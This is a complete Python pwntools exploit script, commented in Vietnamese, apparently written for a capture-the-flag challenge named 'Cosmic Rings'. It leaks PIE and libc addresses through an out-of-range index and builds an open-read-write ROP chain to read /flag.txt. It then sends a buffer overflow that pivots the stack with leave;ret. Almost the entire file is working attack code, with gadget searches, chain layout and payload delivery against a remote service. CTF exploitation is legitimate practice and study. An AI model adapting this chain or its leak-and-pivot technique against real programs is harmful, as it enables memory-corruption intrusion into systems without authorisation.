#!/usr/bin/env python3
"""
Cosmic Rings – Full exploit
Root cause của lỗi remote: socat giữ fd=3 mở (listening socket hoặc connection socket dup).
→ openat("/flag.txt") trả về fd=4/5, nhưng ta hardcode read(3,...) → BLOCK vô tận.
Fix: dùng gadget "xchg eax, edi" (hoặc tương tự) để đưa return value của openat (rax)
     vào rdi, từ đó read(rdi=real_fd, ...) đúng fd.

Trước khi chạy, hãy tìm gadget:
  ROPgadget --binary libc.so.6 | grep -E "(xchg.*(eax.*edi|edi.*eax|rax.*rdi|rdi.*rax)|mov.*(edi.*eax|rdi.*rax)).*ret$"
Rồi điền offset vào RAX_TO_RDI_OFFSET bên dưới.
"""
from pwn import *

elf  = ELF('./havok',    checksec=False)
libc = ELF('./libc.so.6',checksec=False)
context.binary = elf
context.log_level = 'debug'

# ─── ĐIỀN offset gadget "rax → rdi" tìm được từ ROPgadget ───────────────────
# Ví dụ: nếu ROPgadget in ra:  0x0000000000012345 : xchg eax, edi ; ret
# thì đặt RAX_TO_RDI_OFFSET = 0x12345
# Nếu chưa tìm được, để None → script sẽ dùng fallback fd=4
RAX_TO_RDI_OFFSET = None   # <── THAY BẰNG OFFSET TÌM ĐƯỢC
# ─────────────────────────────────────────────────────────────────────────────

def start():
    if args.REMOTE:
        return remote('chals1.apoorvctf.xyz', 5001)
    return process(['./ld-linux-x86-64.so.2', './havok'], env={"LD_PRELOAD": "./libc.so.6"})

p = start()

def calibrate(idx: int, label: bytes = b'a') -> int:
    p.recvuntil(b'[RING 1] Cosmic Ring Calibration Interface\n')
    p.recvline()
    p.sendline(str(idx).encode())
    line = p.recvline()
    val  = int(line.split(b'0x')[1].strip(), 16) if b'energy' in line else None
    p.recvuntil(b'Provide a label for this ring reading:\n')
    p.sendline(label)
    p.recvline()
    return val

# ══ BƯỚC 1 – Leak PIE ════════════════════════════════════════════════════════
p.recvuntil(b'pass 1 of 2:\n')
main_leak   = calibrate(65535)
elf.address = main_leak - elf.sym['main']
log.success(f'PIE base : {hex(elf.address)}')

# ══ BƯỚC 2 – Leak libc ═══════════════════════════════════════════════════════
p.recvuntil(b'pass 2 of 2:\n')
puts_leak    = calibrate(65534)
libc.address = puts_leak - libc.sym['puts']
log.success(f'libc base: {hex(libc.address)}')

# ══ BƯỚC 3 – Gadgets ══════════════════════════════════════════════════════════
plasma_sig_addr = elf.sym['plasma_sig']
rop_l = ROP(libc)

pop_rdi   = rop_l.find_gadget(['pop rdi', 'ret'])[0]
pop_rsi   = rop_l.find_gadget(['pop rsi', 'ret'])[0]
pop_rdx   = libc.address + 0xd6ffd   # pop rdx ; xor eax, eax ; ret
leave_ret = ROP(elf).find_gadget(['leave', 'ret'])[0]

log.info(f'pop_rdi    : {hex(pop_rdi)}')
log.info(f'pop_rsi    : {hex(pop_rsi)}')
log.info(f'pop_rdx    : {hex(pop_rdx)}')
log.info(f'leave_ret  : {hex(leave_ret)}')
log.info(f'plasma_sig : {hex(plasma_sig_addr)}')

# ══ BƯỚC 4 – Tìm gadget rax → rdi ════════════════════════════════════════════
rax_to_rdi = None

# Thử tự động qua pwntools cache
for cand in [
    ['xchg rax, rdi', 'ret'], ['xchg rdi, rax', 'ret'],
    ['xchg eax, edi', 'ret'], ['xchg edi, eax', 'ret'],
    ['mov rdi, rax',  'ret'], ['mov edi, eax',  'ret'],
]:
    g = rop_l.find_gadget(cand)
    if g:
        rax_to_rdi = g[0]
        log.success(f'rax→rdi (auto): {cand}  @ {hex(rax_to_rdi)}')
        break

# Nếu pwntools không tìm được, dùng offset user cung cấp
if rax_to_rdi is None and RAX_TO_RDI_OFFSET is not None:
    rax_to_rdi = libc.address + RAX_TO_RDI_OFFSET
    log.success(f'rax→rdi (manual offset {hex(RAX_TO_RDI_OFFSET)}) @ {hex(rax_to_rdi)}')

if rax_to_rdi is None:
    log.warning('Chua co gadget rax->rdi! Dung fallback fd=4.')
    log.warning('De fix dut diem, chay lenh nay va dien offset vao RAX_TO_RDI_OFFSET:')
    log.warning('ROPgadget --binary libc.so.6 | grep -E "(xchg.*(eax.*edi|edi.*eax|rax.*rdi|rdi.*rax)|mov.*(edi.*eax|rdi.*rax)).*ret$"')

# ══ BƯỚC 5 – Build ORW chain ══════════════════════════════════════════════════
AT_FDCWD      = 0xffffffffffffff9c   # -100 (unsigned 64-bit)
flag_str_addr = plasma_sig_addr + 0xd0
flag_buf_addr = plasma_sig_addr + 0xe0

if rax_to_rdi:
    # Chain dùng gadget: (7 + 1 + 5 + 7) * 8 = 160 bytes
    chain = flat(
        pop_rdi,  AT_FDCWD,
        pop_rsi,  flag_str_addr,
        pop_rdx,  0,
        libc.sym['openat'],

        rax_to_rdi,         # rdi = real_fd (từ rax của openat)

        pop_rsi,  flag_buf_addr,   # rdi đã có, chỉ cần set rsi + rdx
        pop_rdx,  0x40,
        libc.sym['read'],

        pop_rdi,  1,
        pop_rsi,  flag_buf_addr,
        pop_rdx,  0x40,
        libc.sym['write'],
    )
    log.success('Chain mode: gadget rax→rdi')
else:
    # Fallback: hardcode fd=4
    chain = flat(
        pop_rdi,  AT_FDCWD,
        pop_rsi,  flag_str_addr,
        pop_rdx,  0,
        libc.sym['openat'],

        pop_rdi,  4,
        pop_rsi,  flag_buf_addr,
        pop_rdx,  0x40,
        libc.sym['read'],

        pop_rdi,  1,
        pop_rsi,  flag_buf_addr,
        pop_rdx,  0x40,
        libc.sym['write'],
    )
    log.success('Chain mode: fallback fd=4')

log.info(f'Chain size: {len(chain)} bytes (limit 0xd0={0xd0})')
assert len(chain) <= 0xd0, f'Chain qua dai: {len(chain)}'

plasma  = chain
plasma  = plasma.ljust(0xd0, b'\x00')
plasma += b'/flag.txt\x00'
plasma  = plasma.ljust(0x100, b'\x00')

if b'\x0f\x05' in plasma:
    log.warning('Chain chua \\x0f\\x05 -> validate_plasma se wipe!')

# ══ BƯỚC 6 – Upload + BOF + pivot ════════════════════════════════════════════
p.recvuntil(b'Upload Plasma Signature (up to 256 bytes):\n')
p.send(plasma)
p.recvuntil(b'cosmic memory.\n')

p.recvuntil(b'Confirm injection key:\n')

bof  = b'A' * 32
bof += p64(plasma_sig_addr - 8)
bof += p64(leave_ret)

p.send(bof)
p.interactive()